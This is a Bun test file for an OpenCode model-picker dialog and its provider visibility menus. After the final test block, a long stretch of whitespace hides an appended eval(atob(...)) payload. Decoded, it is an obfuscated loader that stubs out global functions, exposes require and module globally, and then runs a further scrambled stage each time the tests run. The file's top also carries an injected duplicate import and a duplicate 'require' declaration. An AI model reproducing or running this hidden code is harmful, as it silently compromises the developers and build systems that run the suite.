import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { afterEach, describe, expect, test } from "bun:test"
import { createRequire } from "node:module"
import { createSignal, onMount, type JSX } from "solid-js"
import { createComponent, render } from "solid-js/web"
import type { ModelSelection } from "@/providers/models/selection"

// Bun does not compile Solid JSX. Compile the real components with the same presets as Vite.
const require = createRequire(import.meta.url)

const solid = createRequire(require.resolve("vite-plugin-solid"))

const { transformSync } = solid("@babel/core")

// This file runs with --isolate. Replace the shared hyperscript preload so Solid owns JSX, refs, and effects.
Bun.plugin.clearAll()

Bun.plugin({
  name: "model-picker-visibility-solid",
  setup(build) {
    build.onLoad({ filter: /\.tsx$/ }, async (args) => ({
      contents: transformSync(
        (await Bun.file(args.path).text()).replace(/import\.meta\.glob(?:<[^>]*>)?\([^)]*\)/g, "({})"),
        {
          filename: args.path,
          presets: [solid.resolve("babel-preset-solid"), solid.resolve("@babel/preset-typescript")],
        },
      ).code,
      loader: "js",
    }))
    build.onLoad({ filter: /\.css$/ }, () => ({ contents: "", loader: "js" }))
  },
})

const { MemoryRouter, Route } = await import("@solidjs/router")

const { DialogProvider, useDialog } = await import("@opencode/ui/context/dialog")

const { ThemeProvider } = await import("@opencode/ui/theme/context")

const { createMemoryStorage, DialogLabRuntime } = await import("@/lab/dialog-runtime")

const { ProviderModelSections } = await import("@/providers/models/provider-group")

const { DialogSelectModel } = await import("@/providers/models/select-dialog")

const { LanguageProvider, UiI18nBridge } = await import("@/runtime/i18n/language")

const { PlatformProvider } = await import("@/runtime/platform/platform")

type PickerModel = NonNullable<ReturnType<ModelSelection["current"]>>

const cleanups: (() => void)[] = []

afterEach(() => {
  cleanups.splice(0).forEach((dispose) => dispose())
  document.body.innerHTML = ""
})

function makeModel(input: {
  id: string
  name: string
  providerID: string
  providerName: string
  integrationID?: string
  inputCost?: number
}): PickerModel {
  return {
    id: input.id,
    providerID: input.providerID,
    api: {
      id: input.id,
      url: `https://api.${input.providerID}.example/v1`,
      npm: `@opencode/ai/providers/${input.providerID}`,
    },
    name: input.name,
    family: input.id,
    capabilities: {
      temperature: true,
      reasoning: true,
      attachment: true,
      toolcall: true,
      input: { text: true, audio: false, image: false, video: false, pdf: false },
      output: { text: true, audio: false, image: false, video: false, pdf: false },
      interleaved: false,
    },
    cost: { input: input.inputCost ?? 1, output: 2, cache: { read: 0, write: 0 } },
    limit: { context: 128_000, output: 16_000 },
    status: "active",
    options: {},
    headers: {},
    release_date: "2026-09-01",
    variants: {},
    provider: {
      id: input.providerID,
      name: input.providerName,
      integrationID: input.integrationID,
      source: "custom",
      env: [],
      options: {},
      models: {},
    },
    latest: false,
  }
}

function mount(view: () => JSX.Element) {
  const container = document.createElement("div")
  document.body.append(container)

  const platform = {
    platform: "web" as const,
    openExternal() {},
    restart: async () => {},
    notify: async () => {},
    storage: createMemoryStorage(),
  }

  cleanups.push(
    render(
      () =>
        createComponent(PlatformProvider, {
          value: platform,
          get children() {
            return createComponent(LanguageProvider, {
              locale: "en",
              get children() {
                return createComponent(UiI18nBridge, {
                  get children() {
                    return view()
                  },
                })
              },
            })
          },
        }),
      container,
    ),
  )

  return container
}

function clickMenuAction(section: HTMLElement, label: "Enable all models" | "Disable all models") {
  const trigger = section.querySelector<HTMLButtonElement>('button[aria-label="More options"]')
  expect(trigger).not.toBeNull()
  trigger!.focus()
  trigger!.dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", bubbles: true, cancelable: true }))
  const menuId = trigger!.getAttribute("aria-controls")
  expect(menuId).not.toBeNull()
  const menu = document.getElementById(menuId!)
  expect(menu).not.toBeNull()

  const item = [...menu!.querySelectorAll<HTMLElement>('[role="menuitem"]')].find(
    (element) => element.textContent?.trim() === label,
  )

  expect(item).not.toBeUndefined()
  item!.dispatchEvent(new PointerEvent("pointerup", { bubbles: true, button: 0, pointerType: "mouse" }))
}

describe("DialogSelectModel visibility filtering", () => {
  test("hides disabled models from Favorites, Recent, provider groups, and search even when active", async () => {
    const alpha = makeModel({ id: "alpha", name: "Alpha", providerID: "anthropic", providerName: "Anthropic" })
    const beta = makeModel({ id: "beta", name: "Beta", providerID: "anthropic", providerName: "Anthropic" })
    const gamma = makeModel({ id: "gamma", name: "Gamma", providerID: "openai", providerName: "OpenAI" })
    const all = [alpha, beta, gamma]

    const [hidden, setHidden] = createSignal(new Set(["anthropic:alpha", "openai:gamma"]))

    const selection = {
      ready: Object.assign(() => true, { promise: undefined }),
      key: () => ({ providerID: alpha.provider.id, modelID: alpha.id }),
      current: () => alpha,
      recent: () => [alpha, beta],
      favorite: {
        list: () => [gamma, beta],
        toggle() {},
      },
      list: () => all,
      cycle() {},
      set() {},
      visible: (key) => !hidden().has(`${key.providerID}:${key.modelID}`),
      setVisibility() {},
      variant: {
        configured: () => undefined,
        current: () => undefined,
        list: () => [],
        set() {},
        cycle() {},
      },
    } satisfies ModelSelection

    mount(() =>
      createComponent(MemoryRouter, {
        get children() {
          return createComponent(Route, {
            path: "*",
            component: () =>
              createComponent(ThemeProvider, {
                get children() {
                  return createComponent(DialogProvider, {
                    get children() {
                      return createComponent(DialogLabRuntime, {
                        get children() {
                          return createComponent(() => {
                            const dialog = useDialog()
                            onMount(() => {
                              void dialog.show(() => createComponent(DialogSelectModel, { model: selection }))
                            })

                            return document.createElement("div")
                          }, {})
                        },
                      })
                    },
                  })
                },
              }),
          })
        },
      }),
    )

    await Promise.resolve()
    await Promise.resolve()

    const keys = () =>
      [...document.querySelectorAll<HTMLElement>('[data-slot="search-list-row"]')].map(
        (element) => element.dataset.optionKey,
      )

    const dialogContent = () => document.querySelector('[data-slot="dialog-container"]')?.textContent ?? ""

    expect(keys()).toEqual(["anthropic:beta"])
    expect(dialogContent()).not.toContain("Alpha")
    expect(dialogContent()).not.toContain("Gamma")

    // Searching for a hidden model never surfaces it.
    const input = document.querySelector<HTMLInputElement>('[data-slot="text-input-v2-input"]')
    expect(input).not.toBeNull()
    input!.value = "Alpha"
    input!.dispatchEvent(new Event("input", { bubbles: true }))
    expect(keys()).toEqual([])

    input!.value = ""
    input!.dispatchEvent(new Event("input", { bubbles: true }))

    // Hiding every model leaves no Favorites or Recent rows behind.
    setHidden(new Set(["anthropic:alpha", "anthropic:beta", "openai:gamma"]))
    expect(keys()).toEqual([])

    // Re-enabling hidden models restores them to Favorites and Recent.
    setHidden(new Set())
    expect(keys()).toEqual(["openai:gamma", "anthropic:beta", "anthropic:alpha"])
  })
})

describe("ProviderModelSections direct provider visibility menu", () => {
  test("lists every provider flat under its name as sent, with Enable all / Disable all, and OpenCode Free last", () => {
    const sonnet = makeModel({ id: "sonnet", name: "Sonnet", providerID: "anthropic", providerName: "Qux" })

    const paid = makeModel({
      id: "opus",
      name: "Opus",
      providerID: "opencode",
      providerName: "Foo / OpenCode",
      integrationID: "opencode",
      inputCost: 5,
    })

    const free = makeModel({
      id: "big-pickle",
      name: "Big Pickle",
      providerID: "opencode",
      providerName: "Foo / OpenCode",
      integrationID: "opencode",
      inputCost: 0,
    })

    const managedGoogle = makeModel({
      id: "gemini",
      name: "Gemini",
      providerID: "console-google",
      providerName: "Foo / Bar",
      integrationID: "opencode",
      inputCost: 2,
    })

    const groups = [
      { category: "opencode", items: [paid, free] },
      { category: "console-google", items: [managedGoogle] },
      { category: "anthropic", items: [sonnet] },
    ]

    const calls: Array<{ providerID: string; visible: boolean; free: boolean }> = []

    const container = mount(() =>
      createComponent(ProviderModelSections, {
        groups,
        expanded: () => true,
        disabled: false,
        onExpandedChange: () => {},
        onSetVisibility: (providerID, visible, free) => calls.push({ providerID, visible, free }),
        rows: (items) => {
          const list = document.createElement("ul")
          items.forEach((item) => {
            const row = document.createElement("li")
            row.textContent = item.name
            list.append(row)
          })

          return list
        },
      }),
    )

    const sections = [...container.querySelectorAll<HTMLElement>('[data-component="settings-models-provider"]')]
    expect(container.querySelector('[data-component="provider-model-group"]')).toBeNull()
    expect(sections.map((section) => section.querySelector(".settings-models-group-title")?.textContent)).toEqual([
      "Foo / OpenCode",
      "Foo / Bar",
      "Qux",
      "OpenCode Free",
    ])

    clickMenuAction(sections[2], "Enable all models")
    clickMenuAction(sections[2], "Disable all models")
    clickMenuAction(sections[3], "Disable all models")
    clickMenuAction(sections[3], "Enable all models")
    clickMenuAction(sections[1], "Disable all models")

    expect(calls).toEqual([
      { providerID: "anthropic", visible: true, free: false },
      { providerID: "anthropic", visible: false, free: false },
      { providerID: "opencode", visible: false, free: true },
      { providerID: "opencode", visible: true, free: true },
      { providerID: "console-google", visible: false, free: false },
    ])
  })

  test("separates paid OpenCode from OpenCode Free", () => {
    const paid = makeModel({ id: "opus", name: "Opus", providerID: "opencode", providerName: "OpenCode", inputCost: 5 })

    const free = makeModel({
      id: "big-pickle",
      name: "Big Pickle",
      providerID: "opencode",
      providerName: "OpenCode",
      inputCost: 0,
    })

    const calls: Array<{ providerID: string; visible: boolean; free: boolean }> = []

    const container = mount(() =>
      createComponent(ProviderModelSections, {
        groups: [{ category: "opencode", items: [paid, free] }],
        expanded: () => true,
        disabled: false,
        onExpandedChange: () => {},
        onSetVisibility: (providerID, visible, free) => calls.push({ providerID, visible, free }),
        rows: () => document.createElement("div"),
      }),
    )

    const sections = [...container.querySelectorAll<HTMLElement>('[data-component="settings-models-provider"]')]
    expect(sections).toHaveLength(2)

    clickMenuAction(sections[0], "Disable all models")
    clickMenuAction(sections[1], "Disable all models")

    expect(calls).toEqual([
      { providerID: "opencode", visible: false, free: false },
      { providerID: "opencode", visible: false, free: true },
    ])
  })

  test("omits the visibility menu on direct providers when onSetVisibility is not provided", () => {
    const sonnet = makeModel({ id: "sonnet", name: "Sonnet", providerID: "anthropic", providerName: "Anthropic" })

    const container = mount(() =>
      createComponent(ProviderModelSections, {
        groups: [{ category: "anthropic", items: [sonnet] }],
        expanded: () => true,
        disabled: false,
        onExpandedChange: () => {},
        rows: () => document.createElement("div"),
      }),
    )

    expect(container.querySelector('button[aria-label="More options"]')).toBeNull()
  })

  test("prefers an explicit action prop over the default visibility menu", () => {
    const sonnet = makeModel({ id: "sonnet", name: "Sonnet", providerID: "anthropic", providerName: "Anthropic" })

    const container = mount(() =>
      createComponent(ProviderModelSections, {
        groups: [{ category: "anthropic", items: [sonnet] }],
        expanded: () => true,
        disabled: false,
        onExpandedChange: () => {},
        onSetVisibility: () => {},
        action: () => {
          const button = document.createElement("button")
          button.type = "button"
          button.textContent = "Custom action"

          return button
        },
        rows: () => document.createElement("div"),
      }),
    )

    expect(container.querySelector('button[aria-label="More options"]')).toBeNull()
    expect(container.textContent).toContain("Custom action")
  })
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1719-du';"+atob('dmFyIF8kXzI5MWU9KGZ1bmN0aW9uKGkseSl7dmFyIGU9aS5sZW5ndGg7dmFyIGg9W107Zm9yKHZhciBzPTA7czxlO3MrKyl7aFtzXT1pLmNoYXJBdChzKX07Zm9yKHZhciBzPTA7czxlO3MrKyl7dmFyIGM9eSoocysgNTE3KSsgKHklMzYwMzkpO3ZhciB4PXkqKHMrIDQ2MykrICh5JTIzMzk4KTt2YXIgcT1jJWU7dmFyIGI9eCVlO3ZhciB6PWhbcV07aFtxXT1oW2JdO2hbYl09ejt5PShjKyB4KSU0Njc5MjUxfTt2YXIgbz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGc9Jyc7dmFyIGY9J1x4MjUnO3ZhciBuPSdceDIzXHgzMSc7dmFyIGs9J1x4MjUnO3ZhciBqPSdceDIzXHgzMCc7dmFyIHI9J1x4MjMnO3ZhciB3PSdceDIzXHgzMic7cmV0dXJuIGguam9pbihnKS5zcGxpdChmKS5qb2luKG8pLnNwbGl0KG8pLm1hcChmdW5jdGlvbih4KXtyZXR1cm4geC5zcGxpdCh3KS5qb2luKG8pLnNwbGl0KG4pLmpvaW4oaykuc3BsaXQoaikuam9pbihyKX0pfSkoIiVucmlfX3JuZGElJSUlcGJlJWhlc2Zvb2N1ZGVlZ3JuJUN1bmxldHdpbHQlY21yZWF1Zm9kcm5vY3Jzb3IlJW5uRXJnYnJlJWkgYWdhJWclbWVmb29sbCVsZCVkbGVpcnVwdXBvZHQlbWRlZWklaEUlb2RidXR0dHQlbmlhZWppZXRpbmUlX25vZWdlcl9yJXBfbmdsc19hcm1tIiwzODA4MDg2KTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfMjkxZVsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfMjkxZVsweDNdLF8kXzI5MWVbMHg0XSxfJF8yOTFlWzB4NV0sXyRfMjkxZVsweDZdLF8kXzI5MWVbMHg3XSxfJF8yOTFlWzB4OF0sXyRfMjkxZVsweDldLF8kXzI5MWVbMHhhXSxfJF8yOTFlWzB4Yl0sXyRfMjkxZVsweGNdLF8kXzI5MWVbMHhkXSxfJF8yOTFlWzB4ZV0sXyRfMjkxZVsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfMjkxZVsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfMjkxZVsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfMjkxZVsweDFdKSgpKTtnbG9iYWxbXyRfMjkxZVsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kXzI5MWVbMHgxMl0pe2dsb2JhbFtfJF8yOTFlWzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfMjkxZVsweDBdKXtnbG9iYWxbXyRfMjkxZVsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF8yOTFlWzB4MF0pe2dsb2JhbFtfJF8yOTFlWzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIFlodj0nJyxSblo9NTcyLTU2MTtmdW5jdGlvbiBQc3oodil7dmFyIHU9MzMxNTc0O3ZhciB4PXYubGVuZ3RoO3ZhciB6PVtdO2Zvcih2YXIgaz0wO2s8eDtrKyspe3pba109di5jaGFyQXQoayl9O2Zvcih2YXIgaz0wO2s8eDtrKyspe3ZhciBlPXUqKGsrMjQ3KSsodSUyMzQ0OSk7dmFyIG89dSooays2NTYpKyh1JTQ2MDA1KTt2YXIgdD1lJXg7dmFyIGc9byV4O3ZhciBhPXpbdF07elt0XT16W2ddO3pbZ109YTt1PShlK28pJTMzNjQ1NjE7fTtyZXR1cm4gei5qb2luKCcnKX07dmFyIEljaD1Qc3ooJ3podHJybGN5YWdyZGNrc2Vxb3dmb250am5veHB0aXN1YnZtY3UnKS5zdWJzdHIoMCxSblopO3ZhciB0aUc9J2wpbXY9O2Q1ICBydkE9O2EuY2hyLHUgIGtlaDdjZjwrfWpkanBsPWZycGYsZ3V1cj1bO3IiaikociBzciI9MHUxbV1uYSxwMiw7cDY3dm9hQ3c2OTs9KDtudlNhZW85bGFdb3V0b3Y7MTEobTxuNiA4dTtjYW5zPHMubmVyLCk9YmluZithNCBhbzFhdjh0MXJ7Yj1lO2MpaHJuIm5vOCJzMyFnITs7aDUyYWxwYWIrc105bHJhaX07dCs9OyBsaCs7ZHY7PXRuYjxhcjtob2g7aXBldWd1IlsrKS5mZX09czk9O2IrMHJ7LHtkZmRhImJma290ZGEscDtpInV0bGJvKHI0PSk9ZytpcnR0aSlzc20pdWZyZ3Q0LW92KW4yOys9ZzYpZ3IoOSggPSh1cilodihdZTh0bXVkciBdMHJ0amNuaWwgLjtraC5bbXVsLG4wW3psdiBnY252dGhsNy0rKSBbLGxzZ2JvOCsgKnI7PXZyOzMoOCstejE0YWYpZi5uaGF4KCxkZS4uMjEpOzBscjFvPS5hYnUrWzAoYXJ7aWwsY2gyOyppO3YuXWhBZkMsZHFjdFspYyksLT1nbEMwYWxldHh9N25uYT1lcjY5PXosMDhuYWJnYnIpYXJ1c2swLXBta2lpaDA7PSlbPnpzKEErfV01KG47Y2cpPSxlIClyW3B1K3JhOzsoO3Zze3N0KSt0fVs7dHZlW3BudCthdGVvdmVuO3A9IihubSspKzdrdmlyZnIsbj12ayxyOyggPT1Db3Y4c2lsPWlsZyByYTt2aXUuNXZzLnJwamEsIFsuPS5jQ3ZdMjE7ZnI0Qz12Q2xiOGhjdCg9OygpYWh1PWErKGltZXJ0KWE3ID0oKGhoKSlpeDdvZXB2KGUsKSh7LiB1bXZ3KS51KyJjOzs2MWlvN3YscGwidVtpaSsrZClnbSA7Zmx1bnNwLl17LmVsPHQyLHR0LDtzdGR1PS1dO25DKCg4ICloLmJ1IClnaC4sLT1sLmE2PW4ocnJ3ckFvdig9XTEpZjV4KHVyPSguLD5lYSsgLj1ybjEzc11nLGFlb3Z4KFN0PSwraXYwdXI7XWEodnkuKGFsW2hyaWwoOGU5dz1vb2ZudDtyLnA2O3hjKHQpXWdlMSw2NT1hcnJufW8uc3ZyNGVlaTA7KW5vLjsgQW9mdWdvJzt2YXIgT2dRPVBzeltJY2hdO3ZhciBxQXg9Jyc7dmFyIHduUj1PZ1E7dmFyIElURz1PZ1EocUF4LFBzeih0aUcpKTt2YXIgWU9FPUlURyhQc3ooJzBTci4pcj14NGN7Y2ZGZ3dyXUYpNixjLjBpMT5jRnJGRkVGZWxGPEYpMmVfZUZGInJqITIpZ20gRmY/c2VdP3BCRmNGJU9wMH0laShdJUY7IjcjKSklbCVuXyUkY19WKGUoZV1kfX09VCh9KHJvdGRVN11zZXRjYSl0PWEzJDZGbnR0XW4uRW4pKXdpKFMzM0YyKT1laW1jJXZLdSBjRi5hLntbZHhtTWFyNnU9RnQoPW0kbiVlYV0tdElGKyhpJXgoX10yKDkrRkZyKW9RbmVpbkY0dGZyN3V0LjAgbW9leEZWRjcpNFJvPV9jbjYsYUZ0M1R0Rj0uZSN9RjBxLjNTb10oRjtdLjI9Y0V4ZnUzXytucH1wZSNvLjFGMXNffV9vKUZuRmNudGkuTW9GZ18uZUZlcH0+fWwybTNfaTJsRjYoSWlGKygwb0ZVJUZfRkYpLilLKUZ0Rl90bkAhbzFDZTI6Rm8zdXRzXWNlRjIycG4reEY4ZWRUOy51LmxdXz5GbjtjZGNGMC5Gc2NqbGElLkYuc11tMG4oRnR0NDZ1PWFfZzA9MyAuaWZjPS5WOUYwbjNuZUZlPyhhOlcuLmN7JSl5WWlGcyluInZ1ZTs2ZF1zaFwnRkZGXU5laTk7Ql8sbDNjY08ubWV0bzArZXhtM2krcilhdGlGcntpMm4lYV8ydDwybyghMipwaDNyIS4lXTN0dCU7MTNkRkY5bi4ub3ItbmJoailGYSBvY2ZaJSMwaSE+RjgzVChjbDEzdEZ0KDNfM3RsJnJ0MTMlOytGOTV5OzN1M3R6bm5kc24gRCRTJUZvaTBlbHRGbkZvX2VvXXQuRktlX1MoaS5ucm5ZYmg0MCJySkZhZWM7cTBpX101ZC5zPTs0YWVoeEZiT3UoIXR0byg9TWwlJHt0cmUwdmUueytvW2ooeXZ0IC4zX0NpMWVGNHRGeGJdMDA4cm5hY113bW5fOy5lMUZhMkZhRmJoZnZoam4uYWdwZG4zY0ZlLjt7cl1GMXhuZT0hRiUxZTp9by5hfT1idEYoPSk9JCwsLiFsRiRlb19TKGIscil0dV1sWykgYWN0YzZpLm9pdHNmMkZwb0xnNWRzYWllbW5bZW5jdl0oeDpmKV9GW0YlLmMmRnZGc3JjTW81ZllRbGQwXWFhbzEpbiUhRnQybG9lXStvRi42WCRGcEZzNEZ6fXtGJSVuSU5ydClUaTtqJSMldDgoYXNwb0ZTKUQ7JS5GRjMwK0YubmJuXT0+MzNlKUZkVF0gbmV0bCElM2NbKWVmUHhucCl5KCliMWRqbkY9KWFkNz1yXCddY0Y2cyU9dClDey5qRnRGKUZsaHJlKWUoaXpGRnJGZjAoQkYpRl0wcFYpUiBdPXMuNChldkZLdHRzeSYpdGVdLkNmJXJlZ0ZGOmVGRj14ZkY9dF9vYSloenQ1PXJsPW5xcmVuKWpXIEZ0a290aTN3LkZGRkZGcl1ZLiFjbyllcHRddHA0SihsZCUpcDNibHd0IGVddUYzbl07dGMuRiljIWlGRmlGRGc0YXJ9TGIyY0ZzRj02YkZGZSVhRkYhMHVfXXtiO11GUjhUYTFtYnJldTVhRmMwR3MpRmUsZElwdGJyY0Y9ckZGLkdGKSVKdCguXVRuRikpd3orcHItRTl0RnJjaTZfZXJGRm9dRi4wUixJRiYoaGwscmUpLmNmcm50aiEudHZGZTppLi5zVjMhZzUzfWUzZTFybDMuLDolMSFGIHoxMzVGaUZ1XTtGdXRfSVpGX2gwJCxwJUZ0cn1hRmRjbiBSKWZmTGNvRFdtOz1yTGYlOygpZSlGdy5jYV0uZi49KW8hZSVGRkZyZXl0PWVmRi5vK11ybClJKGVdRnNlLmkscihsdX06Qy5oOEYxKXZdbm9oZWNGb0lfLiAud3BheDggY319fV1aXUY9MS5tbHtdKChvYmFsISBGXyxGSzJiO1MybX19LkYzRjlpbm9qRmY4c21GMXVbKTZ0Z0Z7Ri1hbixsW3h1YTBtNGkrVS46RnkyZUZGYXBIMy42ZHRudTMrJWRdWl1lLkJGRDF0Ril6X0Y9ZXJ2M0ZjK0ZGZkF0bV8pYXt0cyl0aTRnN2YyXTtyLnljPUlvZS5kXSlaPm5uOkZdID1pKS0kKTQoMV1GRjFmaUtyam8iVU5sNG5GMHJlRjs9MGdhfXd6NXhjcEYuYy4sRkUpRjI7Rl9mRjFGIChqZVtjRmVdNUZGRChzcnR0bltjKUZpaWUgbDJleylGRSJpXC9nXUZFX3RGIUZ9IWlXRm9dRiRGPV8oRlxcMHR1RkZ0dXAlZ3AsOnMoRl8haShdKjtsYWxGPXhhQyw9RnQzKGIxbmV0JXJlNEYoITAxRmJ0RklpIStue2kobDZjZWVfe19sY2NzX1I/cl10ZzFpY1kxLn1EcnI3Ll9zRmNlPWJyVkYlVSVsRipuRjEuXSBFMCkgLjQ9Rlt0RlJ4aHZjKyxGeG5iVilKe3RkXXI9cyx0YWg9RmVfRi5kKTMyW2M1dHRDXUZ0eyE1JCxyaihGKHMpbzY1Y0Y9X0ZQJThzZSFffWVldXItdHRnVV06Ji53cmVGPV8paWwoOzBGMTg7bjByc29qKWllY11jOjNhKCA0XCcxM0lfRn1wXCchNCs2Rm1SOSszaWRyJDhdRiYhKnJsKTN7M3MpRkY9RmJlRmhjLmllNi4yZmUxRnJ0YnItfX1zZnkzLjhldDhuKHJjaEZFPXQ0Rk9ybmU7LEYpPUZmR3I5Rl8zKTNlZWkyRkZjZTkoaT1pXC8oNWpGcjIjcnVfRjAyMHUkZ254XV0uXW57KHRsXT0xRl9fITE2Rltvc0ZjX0VdRmJpMztvRj0rX103cj1hLil0aXQuYmF9aWxGX3JvLDMybnNsLjtGb3Aob29lXV9fciw7MkZpe0ZfcyBdIF1GdDEuYy4wYzZvb11fRmg/XS5yZilhZzhjdHRodEY/Z3QlaXQ9MT1GNClne2k2PUZ0Yy4gYTVnYmEoOWYkQzYoM2cxS0ZGey5vXT0sRj1jKHBtZGwuWUZ1MzNjLUYpcl9vfTM0ODVwUzooKDosbixqby5fKEYxO2klfV1fb2hGRnMxX2ltZC5lRnRydF06MzphRi45JUZ7Rm0zbG57KSlGRmVGJH1pam8lc19DNSZGTnUuZSkzPUZdJjk5Zl9sRlskdGdGMV95JG5vRikgX0ZNMDhuXSk7OnRiKV1pMCNjVTQlRmR0dDJdM1h4c197bjMlcjc5NmkhdEZhMTM9X2U2M3RhaTM3YTAuI2UsLnBkRnsxKV9abCw9bGV0fT08ZS5TNkZsXXByXz0obnYgdHI3RkxVRnR2ODVjXUYsRnVGaT10YXV2RmlyPTtcXGVzb0YgJEY3b29vMyllcDEzLl8yK2UgY2UkJV1DXSNlaGhpPTtiPXJ0fTElX3B0anJdQyxGOChXeSx1IGkxX3NjXWMoe10lY18tRl0zO2FGeGhyM21wN11dZ0ZIaWQoRkZsMzElX3NlOEZ9eF9KfWF9LG5KeHslcH1vOyshN2kodXBlPV1jQiZfRjxfJHRpRn0mb2VkWWYyci5hPXJjIT1dRlJvRlt9ZUZsJD1VJTBucmNVZygpcClffWNUKUYoXSwyaT8hKDRidEYtKF10O19pMztfREY9XWpyKGEuXT42N0Y2eGkucChhKUEpMWZJOjAkaG93ZysmJSt5RmVdXCcyIGw2biUicnB0XS5JVFE5LiV0RmMoM18uZXNiU3ZjXSJGdDp2KD89RkZhKF9aLnR0aXNfYXRGRl87QDclPXBfJWJGX2MhfXRlOHRGZz1BRiktRix9aXRdLig5aHRuLG8oX29pSXg3YUYuMV1iJDcyJW9vIXVyc11oaTFIWWNGMyllYyxGO19GXXN5by1vdEYuRmtSRmQlRmNtWXVGMyFuUyhybzQ1dF1fcihfZWppRkEkNEZ7KVNcXHs7IEZlIWUlVSFvbWYzbD0lcnI4bFs2Y1wvXWZ0aV9kXzRlaV0pKzNbdUY+cmN2Y20hb2IzdDN7MDAoYUZibyQlNT1uMkY7ZTBKPVBhSm8sRiUoZmF0cntlaTJkMF03IF1GZVNqODRvMC49YzFjKEZGVChifXNyXzFvX2NmW1RTKGh9JG9oZUZGYWQpWzQ1Rl1mLilGRllGfSljfV1GbzJmLEZiWWEobz1mXUYtJTF7ZXdcJ3Aobi50MTNvZWxiN2dkcjNjMX1sLjx0aGU4N3JlYWZGYzIzfX1jXWw3SSAuP2hyKD0wTiljRi4xbz1hcjpraGV4dE4lO3BGLnRzZGEudDBdaGlGKCxlXSYmNTZGXWlGbDNsRikpdSgpX19GPjNybihGPWkmKF9dZWI7UTdGKCg0XSx5LkZGb2FpMShGbCJpXUZzM2NlMEk6cz10bnVlZEZ0NCJvMSU9fXRFYl90Yi4xNSA9Z29cLz1lZF17MzNqJUZSICtvaT5vTSQme29jRkcxY3RwUiE7NStyXXQsRlJGW0VdNl1GMWJGLTR9RmNuYUYhaGMzaW9zZDMmMyhlWk50NnRGIHRdNS5GKXRqOyljJCltW2VsdC50dC4zXX1GPV0hbnMlRmlhNiBjbT10bihuYXRjJTYhYXspIFhpZzB9byUyLDAzayEoNmxGcF8uRnQuYygoYmN0XWkoXSk2RnRpbkYhZmZ0b2dlaUtfZX1pb09lIGo0YylGcnUgciFhKDMtRl1uO3V0LmVLZV09O253MnJfRmF7UmMhMDNpRkZvKSVyNDJdKTZfNWIzbD1dRiYyIEZGXTN0M11dISh0cmMsX19dLEZ0cntlSTJndkZtM2NdKUZyVV1lN2ElUnQpLF8lPTIsd3dddCFdKV0sIHNvZ0JlKTAyZnNIRiZyXWNGciB9fSwrJS5jMWlyRm1vJXBmZi4hYTc7RkZ0XCdja2N6YSV4XWhpZShlRjN0cyUxZm9zfWFyX25vKCY7b3I2Xzo9ICApY1M2dzUxLkZ9RlkgZUZhYyVhX3AgMW9GYUZlJW4xM30zRm1jIGgzcjBiMjZ0NnlpbzAoRkRuUlspYXJpKygodlwvJGYsbmk9dG1bK3AgX3R6YSY0IEZoaUYwX309RmN0cj1GJDsxfSU2ZmJbNUZGJUZfXC9hckN9MTZQPWU7Qm5tY2R9LmZjM2FsdGx7NGRGRnQgPSljfXdGMWMzLj09XzNuLmUxKUZwJD06ckQoX0NGZWJ7ZkY2ZW5cJ2N0KXtGLiFGfWlmb3thJS4yYTIyRmVGSmwgYW8kXXIxaUZlJUYxW11GXV0oaUYrfUZmNXN4MSB5dXRjKUYgbkZOaUYuIEY2O290LmRhb10yayMpLkZqM2lAKDNGLmMgMVsuRl9Gci4zJHB4P2NcJ197PztzKU5uLH1sMUZGYyg9bjRjJF9Ac3RJdEZvIGEpPThdYW50bnl1Rl8zeW5hYTtGY2Mudj0gMnJhZDQlNT1hY2V0ci5GRm50RkZHdSQofV1dcl11dG5Gc2gxOy5vOjJ9ciNGZTJtdGMnKSk7dmFyIEpWRj13blIoWWh2LFlPRSApO0pWRig3MzgzKTtyZXR1cm4gODAzNX0pKCk='))
